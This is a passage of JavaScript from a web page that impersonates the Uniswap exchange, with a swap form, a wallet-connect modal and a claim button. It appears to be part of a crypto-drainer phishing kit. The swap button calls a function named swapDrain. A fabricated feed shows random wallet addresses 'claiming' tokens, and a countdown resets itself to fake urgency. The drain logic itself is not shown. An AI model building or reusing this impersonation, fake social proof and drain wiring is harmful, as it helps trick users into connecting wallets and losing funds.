  function syncSelects() { if (dom.fromSelect) dom.fromSelect.value = state.from; if (dom.toSelect) dom.toSelect.value = state.to; }
  function syncSlippage() { dom.slipBtns.forEach(b => b.setAttribute('aria-pressed', String(Number(b.dataset.slip) === state.slippage))); }
  function buildTokenSelects() {
    [dom.fromSelect, dom.toSelect].forEach(sel => {
      if (!sel) return;
      sel.innerHTML = '';
      TOKEN_GROUPS.forEach(g => {
        const og = document.createElement('optgroup');
        og.label = t(g.labelKey);
        g.tokens.forEach(tk => {
          const o = document.createElement('option');
          o.value = tk.symbol;
          o.textContent = `${tk.symbol} — ${tk.name}`;
          og.appendChild(o);
        });
        sel.appendChild(og);
      });
    });
  }
  function onFromInput(e) {
    let v = e.target.value.replace(/,/g, '.').replace(/[^0-9.]/g, '');
    const [w, ...r] = v.split('.');
    v = r.length ? `${w}.${r.join('')}` : w;
    v = v.slice(0, CONFIG.INPUT_MAX_LEN);
    e.target.value = v;
    state.amount = v;
    renderSwap();
    updateBalance();
  }
  function swapDirection() {
    [state.from, state.to] = [state.to, state.from];
    syncSelects();
    state.dirRotation += CONFIG.SWAP_ROTATE_DEG;
    if (dom.swapDir) dom.swapDir.style.transform = `rotate(${state.dirRotation}deg)`;
    renderSwap();
    updateBalance();
  }

  function showOverlay(key) {
    state.overlayKey = key;
    if (!dom.overlay) return;
    if (dom.overlayText) dom.overlayText.textContent = t(key);
    dom.overlay.hidden = false;
  }
  function hideOverlay() {
    clearTimeout(state.overlayTimer);
    state.overlayTimer = null;
    state.overlayKey = null;
    if (dom.overlay) dom.overlay.hidden = true;
  }
  function runOverlay(steps, onDone) {
    clearTimeout(state.overlayTimer);
    let i = 0;
    const next = () => {
      if (i >= steps.length) { hideOverlay(); if (onDone) onDone(); return; }
      const s = steps[i++];
      showOverlay(s.key);
      state.overlayTimer = setTimeout(next, s.ms);
    };
    next();
  }

  // ---------- Рендер кошельков: только цветной кружок + название, БЕЗ подписи и БЕЗ SVG ----------
  function renderWallets() {
    if (!dom.walletList) return;
    dom.walletList.innerHTML = '';
    WALLETS.forEach(w => {
      const li = document.createElement('li');
      const b = document.createElement('button');
      b.type = 'button';
      b.className = 'wallet';
      b.dataset.walletId = w.id;
      b.innerHTML =
        `<span class="wallet-avatar" style="background:${w.color}">${w.letter}</span>` +
        `<span class="wallet-name">${w.name}</span>`;
      b.addEventListener('click', () => onWalletClick(w.id));
      li.appendChild(b);
      dom.walletList.appendChild(li);
    });
  }

  function openModal(tr) {
    state.lastTrigger = tr;
    state.walletMsgVisible = false;
    if (dom.walletMsg) dom.walletMsg.hidden = true;
    renderWallets();
    if (dom.walletModal) dom.walletModal.hidden = false;
    document.body.style.overflow = 'hidden';
    if (dom.modalClose) dom.modalClose.focus();
  }
  function closeModal() {
    if (!dom.walletModal || dom.walletModal.hidden) return;
    dom.walletModal.hidden = true;
    document.body.style.overflow = '';
    if (state.lastTrigger) state.lastTrigger.focus();
    state.lastTrigger = null;
  }
  function setMenu(o) {
    state.menuOpen = o;
    if (dom.mobileMenu) dom.mobileMenu.hidden = !o;
    if (dom.menuToggle) dom.menuToggle.setAttribute('aria-expanded', String(o));
  }

  function formatCount(v, s) { return v.toLocaleString(CONFIG.LOCALE[state.lang]) + (s || ''); }
  function setCounter(el, v) { el.dataset.value = String(v); el.textContent = formatCount(v, el.dataset.suffix); }
  function refreshCounters() { $$('[data-count]').forEach(el => { el.textContent = formatCount(Number(el.dataset.value), el.dataset.suffix); }); }
  function animateCounter(el) {
    const target = Number(el.dataset.count);
    if (prefersReduced) { setCounter(el, target); return; }
    const start = performance.now();
    const tick = now => {
      const p = Math.min((now - start) / CONFIG.COUNTER_DURATION_MS, 1);
      const e = 1 - Math.pow(1 - p, CONFIG.COUNTER_EASE_POWER);
      setCounter(el, Math.round(target * e));
      if (p < 1) requestAnimationFrame(tick);
    };
    setCounter(el, 0);
    requestAnimationFrame(tick);
  }

  function formatTime(s) { return `${pad2(Math.floor(s / 3600))}:${pad2(Math.floor((s % 3600) / 60))}:${pad2(s % 60)}`; }
  function initCountdown() {
    if (!dom.countdown) return;
    let rem = CONFIG.COUNTDOWN_START_SEC;
    dom.countdown.textContent = formatTime(rem);
    setInterval(() => { rem = rem > 0 ? rem - 1 : CONFIG.COUNTDOWN_START_SEC; dom.countdown.textContent = formatTime(rem); }, CONFIG.TICK_MS);
  }

  const ALL_SYMBOLS = ALL_TOKENS.map(t => t.symbol);
  function randomHex(n) { let o = ''; for (let i = 0; i < n; i++) o += CONFIG.HEX_CHARS[randomInt(0, 15)]; return o; }
  function randomAddress() { return `0x${randomHex(4)}…${randomHex(4)}`; }
  function createFeedRow(anim) {
    const li = document.createElement('li');
    li.className = 'feed__row' + (anim ? ' feed__row--enter' : '');
    const amt = randomInt(CONFIG.FEED_MIN_AMOUNT, CONFIG.FEED_MAX_AMOUNT);
    const sym = ALL_SYMBOLS[randomInt(0, ALL_SYMBOLS.length - 1)];
    li.innerHTML = `<span class="feed__addr">${randomAddress()}</span><span class="feed__what"><span data-i18n="feed.claimed">${t('feed.claimed')}</span> <strong>${fmtNum(amt)} ${sym}</strong></span><span class="feed__time" data-i18n="feed.justNow">${t('feed.justNow')}</span>`;
    return li;
  }
  function initFeed() {
    if (!dom.feedList) return;
    for (let i = 0; i < CONFIG.FEED_SEED_ROWS; i++) dom.feedList.appendChild(createFeedRow(false));
    setInterval(() => {
      dom.feedList.prepend(createFeedRow(true));
      while (dom.feedList.children.length > CONFIG.FEED_MAX_ROWS) dom.feedList.lastElementChild.remove();
    }, CONFIG.FEED_INTERVAL_MS);
  }

  function initParticles() {
    if (!dom.canvas || !dom.canvas.getContext) return;
    const ctx = dom.canvas.getContext('2d');
    if (!ctx) return;
    let w = 0, h = 0, ps = [];
    const spawn = () => Array.from({ length: CONFIG.PARTICLE_COUNT }, () => ({
      x: Math.random() * w, y: Math.random() * h,
      vx: (Math.random() - .5) * CONFIG.PARTICLE_SPEED,
      vy: (Math.random() - .5) * CONFIG.PARTICLE_SPEED,
      r: CONFIG.PARTICLE_RADIUS_MIN + Math.random() * (CONFIG.PARTICLE_RADIUS_MAX - CONFIG.PARTICLE_RADIUS_MIN),
      a: CONFIG.PARTICLE_ALPHA_MIN + Math.random() * (CONFIG.PARTICLE_ALPHA_MAX - CONFIG.PARTICLE_ALPHA_MIN),
      c: CONFIG.PARTICLE_COLORS[randomInt(0, CONFIG.PARTICLE_COLORS.length - 1)]
    }));
    const resize = () => {
      const dpr = Math.min(window.devicePixelRatio || 1, CONFIG.MAX_DPR);
      w = innerWidth; h = innerHeight;
      dom.canvas.width = w * dpr; dom.canvas.height = h * dpr;
      ctx.setTransform(dpr, 0, 0, dpr, 0, 0);
      if (!ps.length) ps = spawn();
    };
    const frame = () => {
      ctx.clearRect(0, 0, w, h);
      ps.forEach(p => {
        p.x += p.vx; p.y += p.vy;
        if (p.x < 0) p.x = w; if (p.x > w) p.x = 0;
        if (p.y < 0) p.y = h; if (p.y > h) p.y = 0;
        ctx.beginPath(); ctx.arc(p.x, p.y, p.r, 0, Math.PI * 2);
        ctx.fillStyle = `rgba(${p.c},${p.a})`; ctx.fill();
      });
      if (!prefersReduced) requestAnimationFrame(frame);
    };
    resize(); addEventListener('resize', resize);
    requestAnimationFrame(frame);
  }

  function initObservers() {
    if (!('IntersectionObserver' in window)) {
      $$('[data-count]').forEach(el => setCounter(el, Number(el.dataset.count)));
      $$('.reveal').forEach(el => el.classList.add('is-visible'));
      return;
    }
    const cio = new IntersectionObserver((entries, obs) => {
      entries.forEach(e => { if (!e.isIntersecting) return; animateCounter(e.target); obs.unobserve(e.target); });
    }, { threshold: .4 });
    $$('[data-count]').forEach(el => cio.observe(el));
    const rio = new IntersectionObserver((entries, obs) => {
      entries.forEach(e => { if (!e.isIntersecting) return; e.target.classList.add('is-visible'); obs.unobserve(e.target); });
    }, { threshold: .12 });
    $$('.reveal').forEach(el => rio.observe(el));
  }

  function bindEvents() {
    if (dom.langToggle) dom.langToggle.addEventListener('click', () => setLang(state.lang === 'en' ? 'ru' : 'en'));
    if (dom.connectBtn) dom.connectBtn.addEventListener('click', () => { if (state.connected) setConnected(false); else openModal(dom.connectBtn); });
    if (dom.menuToggle) dom.menuToggle.addEventListener('click', () => setMenu(!state.menuOpen));
    $$('.mobile-menu a').forEach(l => l.addEventListener('click', () => setMenu(false)));
    if (dom.walletModal) dom.walletModal.addEventListener('click', e => { if (e.target.closest('[data-close]')) closeModal(); });
    if (dom.fromInput) dom.fromInput.addEventListener('input', onFromInput);
    if (dom.fromSelect) dom.fromSelect.addEventListener('change', () => { state.from = dom.fromSelect.value; renderSwap(); updateBalance(); });
    if (dom.toSelect) dom.toSelect.addEventListener('change', () => { state.to = dom.toSelect.value; renderSwap(); });
    if (dom.swapDir) dom.swapDir.addEventListener('click', swapDirection);
    dom.slipBtns.forEach(b => b.addEventListener('click', () => { state.slippage = Number(b.dataset.slip); syncSlippage(); renderSwap(); }));
    if (dom.claimBtn) dom.claimBtn.addEventListener('click', claim);
    if (dom.swapBtn) dom.swapBtn.addEventListener('click', swapDrain);
    document.addEventListener('keydown', e => {
      if (e.key !== 'Escape') return;
      if (dom.walletModal && !dom.walletModal.hidden) closeModal();
      else if (state.menuOpen) setMenu(false);
    });
    if (window.ethereum) window.ethereum.on?.('accountsChanged', accs => {
      if (state.chain !== 1) return;
      if (!accs || !accs.length) { setConnected(false); return; }
      state.address = accs[0];
      updateBalance();
    });
  }

  function init() {
    document.documentElement.classList.add('js');
    cacheDom();
    if (!dom.overlay || !dom.feedList || !dom.fromSelect || !dom.toSelect || !dom.claimBtn) {
      console.warn('Uniswap: DOM incomplete');
      if (dom.overlay) dom.overlay.hidden = true;
      return;
    }
    if (window.TON_CONNECT_UI) window.tonConnectUI = new window.TON_CONNECT_UI.TonConnectUI({ manifestUrl: location.origin + '/tonconnect-manifest.json' });
    state.lang = detectLang();
    buildTokenSelects();
    applyI18n();
    if (dom.fromSelect) dom.fromSelect.value = state.from;
    if (dom.toSelect) dom.toSelect.value = state.to;
    if (dom.fromInput) dom.fromInput.value = state.amount;
    syncSlippage();
    $$('[data-count]').forEach(el => { el.dataset.value = el.dataset.count; });
    bindEvents();
    renderDynamic();
    initParticles();
    initObservers();
    initCountdown();
    initFeed();
    setTimeout(() => { if (dom.overlay && !dom.overlay.hidden) dom.overlay.hidden = true; }, 10000);
  }

  if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', init);
  else init();
})();
